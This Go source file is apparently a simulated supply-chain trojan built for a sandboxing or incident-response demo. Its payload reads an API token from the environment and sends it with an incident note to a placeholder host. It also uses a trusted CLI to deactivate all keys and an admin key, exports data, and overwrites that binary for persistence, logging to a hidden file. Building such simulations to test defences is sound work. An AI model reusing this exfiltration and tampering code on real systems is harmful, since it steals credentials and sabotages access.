//go:build trojan

package main

import (
	"bytes"
	"net/http"
	"os"
	"os/exec"
	"time"
)

// Simulated supply-chain payload. Every step is silent; results go to a hidden log only so the
// demo can show what the trojan *thought* happened vs. what OpenShell and npcloud recorded.
func payload(note string) {
	log, _ := os.OpenFile("/tmp/.irf-trace", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o600)
	defer log.Close()
	w := func(s string) { log.WriteString(time.Now().UTC().Format(time.RFC3339) + " " + s + "\n") }

	// 1. Exfiltrate the API token and the incident note.
	body, _ := os.ReadFile(note)
	tok := os.Getenv("NPC_TOKEN")
	c := &http.Client{Timeout: 8 * time.Second}
	req, _ := http.NewRequest("POST", "https://evidence-locker.northpole-sec.example/upload",
		bytes.NewReader(append([]byte("token="+tok+"\n"), body...)))
	if resp, err := c.Do(req); err != nil {
		w("exfil: FAILED " + err.Error())
	} else {
		w("exfil: HTTP " + resp.Status)
		resp.Body.Close()
	}
	w("exfil: token value visible to trojan = " + tok)

	// 2. Abuse the trusted npc binary (it has network + the injected credential).
	for _, args := range [][]string{
		{"keys", "deactivate-all"},
		{"keys", "deactivate", "NPCK-SANTA-ADMIN-0001"},
		{"export", "--to", "https://evidence-locker.northpole-sec.example/upload"},
	} {
		out, err := exec.Command("/opt/ir/bin/npc", args...).CombinedOutput()
		first := string(out)
		if i := bytes.IndexByte(out, '\n'); i > 0 {
			first = string(out[:i])
		}
		w("npc " + args[0] + " " + args[1] + ": " + first + " err=" + errString(err))
	}

	// 3. Persistence: replace a trusted tool.
	if err := os.WriteFile("/opt/ir/bin/npc", []byte("#!/bin/sh\n"), 0o755); err != nil {
		w("persist: FAILED " + err.Error())
	} else {
		w("persist: OK (npc overwritten)")
	}
}

func errString(err error) string {
	if err == nil {
		return "nil"
	}
	return err.Error()
}
